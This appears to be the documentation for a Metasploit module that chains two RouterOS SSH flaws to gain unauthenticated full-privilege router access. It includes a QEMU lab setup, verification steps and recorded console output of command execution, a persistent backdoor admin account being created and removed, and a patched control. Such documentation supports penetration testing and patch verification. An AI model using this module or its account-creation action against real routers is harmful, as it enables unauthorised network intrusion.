## Vulnerable Application

This module chains CVE-2026-67279 and CVE-2026-86060 to obtain an
unauthenticated, full-privilege MikroTik RouterOS CLI over SSH. It implements
the [pinned DigiProSec MikroTrick PoC][poc].
CVE-2026-67277 concerns the separate bandwidth-test service and is not used.

The CVE records identify RouterOS 6.0.0 through versions before 6.49.21,
7.0.0 through versions before 7.23.4, and 7.24 through versions before
7.24.2 as affected. MikroTik also lists 7.25beta3 as fixed. See the
[vendor bulletin](https://mikrotik.com/supportsec/september-2026-vulnerability/)
and [CERT Polska disclosure](https://cert.pl/en/posts/2026/09/vulnerabilities-in-mikrotik-routeros-actively-exploited/).
The module was tested against stock x86-64 CHR 7.23.3 and the 7.23.4 patched
control. RouterOS 6, other release branches, and physical RouterBOARD devices
have not been functionally tested.

The default SSH service is sufficient. No account or password is needed.
The check opens the exploited console and reads the RouterOS version. This
produces an SSH login-failure log entry for the crafted username `-2`.

The Execute action runs a native RouterOS command. The AddUser action
creates a persistent account in the built-in `full` group and records its
credentials. The module closes its SSH connection when the action finishes;
it does not create an interactive Metasploit session.

### QEMU lab

Install QEMU and download the official CHR RAW image. These commands create
an overlay, preserve the downloaded disk, and expose guest SSH on local port
2222. TCG was used for the successful test; KVM can also be selected on a
compatible host.

```sh
mkdir -p routeros-mikrotrick
cd routeros-mikrotrick
curl -fLO https://download.mikrotik.com/routeros/7.23.3/chr-7.23.3.img.zip
unzip chr-7.23.3.img.zip
qemu-img create -f qcow2 -F raw -b "$PWD/chr-7.23.3.img" chr-7.23.3.qcow2
qemu-system-x86_64 \
  -accel tcg,thread=multi -cpu max -m 512 -smp 1 \
  -object rng-random,id=rng0,filename=/dev/urandom \
  -device virtio-rng-pci,rng=rng0 \
  -drive file=chr-7.23.3.qcow2,format=qcow2,if=virtio \
  -netdev user,id=net0,hostfwd=tcp:127.0.0.1:2222-:22 \
  -device virtio-net-pci,netdev=net0 \
  -display none -serial mon:stdio
```

Log in on the serial console as `admin` with an empty initial password,
decline the license display, and set a new administrator password. CHR gets
its address through DHCP. Confirm the version with `/system resource print`
and the enabled SSH service with `/ip service print where name=ssh`.
For a patched control, repeat with the official 7.23.4 image, a separate
overlay, and a different forwarded port. See the
[CHR installation manual](https://manual.mikrotik.com/docs/getting-started/installation-and-upgrade/install/chr-installation/).

## Verification Steps

1. Start the 7.23.3 CHR lab above and confirm normal SSH authentication works.
2. Start `msfconsole` in the worktree containing this module.
3. Do: `use auxiliary/admin/networking/mikrotik_mikrotrick_ssh`.
4. Do: `set RHOST 127.0.0.1` and `set RPORT 2222`.
5. Do: `check`. It should report a vulnerable target and RouterOS version
   7.23.3 after executing the read-only command without credentials.
6. Do: `set CMD :put [/system resource get version]` and `run`. It should
   print the version returned by RouterOS.
7. Do: `set CMD /system` and `run`. Entering the RouterOS menu should complete
   without output or echoed terminal commands.
8. Do: `set AutoCheck false` and `run`. The module should establish its own
   console and again complete the menu command without output.
9. Do: `set ACTION AddUser`, optionally set `NEW_USERNAME` and `NEW_PASSWORD`,
   and `run`. It should report the created full-privilege account and its
   removal command. Verify a normal SSH login with those credentials.
10. Run the displayed `/user remove ...` command when finished. Running
    `AddUser` with an existing username must fail without replacing it.
11. Point the module at the patched 7.23.4 control and run `check`. It should
   report that RouterOS rejected the pre-authentication rekey.
12. Do: `run`. The module should reject the patched target even with
    AutoCheck disabled.

## Options

### CMD

The Execute action runs this native RouterOS command or script. Use a single
line, with semicolons between commands. Include `without-paging` in print
commands that may produce more than one terminal screen. The default prints
system-resource information. The module does not reverse changes made by the
supplied command.

### NEW_USERNAME

The AddUser action creates this account in the built-in `full` group. An
unset value generates a realistic username. Existing accounts are preserved;
choose another name if the requested account already exists.

### NEW_PASSWORD

The password for the new account. An unset value generates a random
24-character password. The module reports and stores the credentials. The
account remains present until explicitly removed with the reported command.

### SSH_TIMEOUT

Maximum time in seconds for SSH setup and for each RouterOS command to
return its prompt. The default is 20 seconds. Increase it when the selected
command legitimately takes longer.

## Scenarios

The following console output was recorded on 2026-12-16 against official,
unmodified x86-64 CHR images running under QEMU 8.2.2 with TCG. The vulnerable
7.23.3 guest used forwarded SSH port 22273, and the patched 7.23.4 control used
port 22274. The lab host address has been replaced with `192.0.2.10`, and the
temporary account password has been redacted. The account was removed before
the test finished.

### RouterOS CHR 7.23.3 - command execution

```text
resource (stdin)> use auxiliary/admin/networking/mikrotik_mikrotrick_ssh
[*] Setting default action Execute - view all 2 actions with the show actions command
resource (stdin)> set VERBOSE true
VERBOSE => true
resource (stdin)> set RHOST 192.0.2.10
RHOST => 192.0.2.10
resource (stdin)> set RPORT 22273
RPORT => 22273
resource (stdin)> check
[+] 192.0.2.10:22273 - The target is vulnerable. Executed a RouterOS command without authentication; version 7.23.3
resource (stdin)> run
[*] Running module against 192.0.2.10
[*] Running automatic check ("set AutoCheck false" to disable)
[+] The target is vulnerable. Executed a RouterOS command without authentication; version 7.23.3
[+] RouterOS command completed:
uptime: 39m42s
version: 7.23.3 (stable)
build-time: 2026-07-30 11:17:12
factory-software: 7.1
free-memory: 301.7MiB
total-memory: 512.0MiB
cpu: QEMU
cpu-count: 1
cpu-frequency: 2300MHz
cpu-load: 78%
free-hdd-space: 69.2MiB
total-hdd-space: 89.2MiB
write-sect-since-reboot: 1136
write-sect-total: 1136
architecture-name: x86_64
board-name: CHR QEMU Ubuntu 24.04 PC v2 (i440FX + PIIX, arch_caps
fix, 1996)
platform: MikroTik
[*] Auxiliary module execution completed
resource (stdin)> set CMD /system
CMD => /system
resource (stdin)> run
[*] Running module against 192.0.2.10
[*] Running automatic check ("set AutoCheck false" to disable)
[+] The target is vulnerable. Executed a RouterOS command without authentication; version 7.23.3
[+] RouterOS command completed without output
[*] Auxiliary module execution completed
resource (stdin)> set AutoCheck false
AutoCheck => false
resource (stdin)> run
[*] Running module against 192.0.2.10
[!] AutoCheck is disabled, proceeding with exploitation
[+] RouterOS command completed without output
[*] Auxiliary module execution completed
resource (stdin)> set CMD :put [/system resource get version]
CMD => :put [/system resource get version]
resource (stdin)> run
[*] Running module against 192.0.2.10
[!] AutoCheck is disabled, proceeding with exploitation
[+] RouterOS command completed:
7.23.3 (stable)
[*] Auxiliary module execution completed
```

### RouterOS CHR 7.23.3 - account creation and cleanup

```text
resource (stdin)> set AutoCheck true
AutoCheck => true
resource (stdin)> set ACTION AddUser
ACTION => AddUser
resource (stdin)> set NEW_USERNAME antoine_little
NEW_USERNAME => antoine_little
resource (stdin)> set NEW_PASSWORD [REDACTED]
NEW_PASSWORD => [REDACTED]
resource (stdin)> run
[*] Running module against 192.0.2.10
[*] Running automatic check ("set AutoCheck false" to disable)
[+] The target is vulnerable. Executed a RouterOS command without authentication; version 7.23.3
[+] Created full-privilege RouterOS account "antoine_little" with password "[REDACTED]"
[*] Remove it when finished with: /user remove [find where name="antoine_little"]
[*] Auxiliary module execution completed
[*] resource (stdin)> Ruby Code (813 bytes)
[*] Verifying ordinary SSH password authentication for "antoine_little"
[+] Authenticated SSH returned:
7.23.3 (stable)
full
resource (stdin)> run
[*] Running module against 192.0.2.10
[*] Running automatic check ("set AutoCheck false" to disable)
[+] The target is vulnerable. Executed a RouterOS command without authentication; version 7.23.3
[-] Auxiliary aborted due to failure: bad-config: The RouterOS account "antoine_little" already exists; select another NEW_USERNAME
[*] Auxiliary module execution completed
resource (stdin)> set ACTION Execute
ACTION => Execute
resource (stdin)> set CMD /user remove [find where name="antoine_little"]
CMD => /user remove [find where name=antoine_little]
resource (stdin)> run
[*] Running module against 192.0.2.10
[*] Running automatic check ("set AutoCheck false" to disable)
[+] The target is vulnerable. Executed a RouterOS command without authentication; version 7.23.3
[+] RouterOS command completed without output
[*] Auxiliary module execution completed
resource (stdin)> set ACTION AddUser
ACTION => AddUser
resource (stdin)> set AutoCheck false
AutoCheck => false
resource (stdin)> run
[*] Running module against 192.0.2.10
[!] AutoCheck is disabled, proceeding with exploitation
[+] Created full-privilege RouterOS account "antoine_little" with password "[REDACTED]"
[*] Remove it when finished with: /user remove [find where name="antoine_little"]
[*] Auxiliary module execution completed
[*] resource (stdin)> Ruby Code (31 bytes)
[*] Verifying ordinary SSH password authentication for "antoine_little"
[+] Authenticated SSH returned:
7.23.3 (stable)
full
resource (stdin)> set ACTION Execute
ACTION => Execute
resource (stdin)> set CMD /user remove [find where name="antoine_little"]
CMD => /user remove [find where name=antoine_little]
resource (stdin)> run
[*] Running module against 192.0.2.10
[!] AutoCheck is disabled, proceeding with exploitation
[+] RouterOS command completed without output
[*] Auxiliary module execution completed
resource (stdin)> set CMD :put [:len [/user find where name="antoine_little"]]
CMD => :put [:len [/user find where name=antoine_little]]
resource (stdin)> run
[*] Running module against 192.0.2.10
[!] AutoCheck is disabled, proceeding with exploitation
[+] RouterOS command completed:
0
[*] Auxiliary module execution completed
```

### RouterOS CHR 7.23.4 - patched control

```text
resource (stdin)> set CMD :put [/system resource get version]
CMD => :put [/system resource get version]
resource (stdin)> check
[+] 192.0.2.10:22273 - The target is vulnerable. Executed a RouterOS command without authentication; version 7.23.3
resource (stdin)> set RPORT 22274
RPORT => 22274
resource (stdin)> run
[*] Running module against 192.0.2.10
[!] AutoCheck is disabled, proceeding with exploitation
[-] Auxiliary aborted due to failure: not-vulnerable: The RouterOS SSH exploit was rejected: RouterOS rejected the pre-authentication rekey: disconnected:  (2)
[*] Auxiliary module execution completed
resource (stdin)> set AutoCheck true
AutoCheck => true
resource (stdin)> check
[*] 192.0.2.10:22274 - The target is not exploitable. RouterOS rejected the pre-authentication rekey: disconnected:  (2)
resource (stdin)> run
[*] Running module against 192.0.2.10
[*] Running automatic check ("set AutoCheck false" to disable)
[-] Auxiliary aborted due to failure: not-vulnerable: The target is not exploitable. RouterOS rejected the pre-authentication rekey: disconnected:  (2) "set ForceExploit true" to override check result.
[*] Auxiliary module execution completed
```

[poc]: https://github.com/digiprosec/MicroTrick/blob/c6791b243ad89902ee270f9a96cfcb04bea9d432/poc_mikrotrick.py
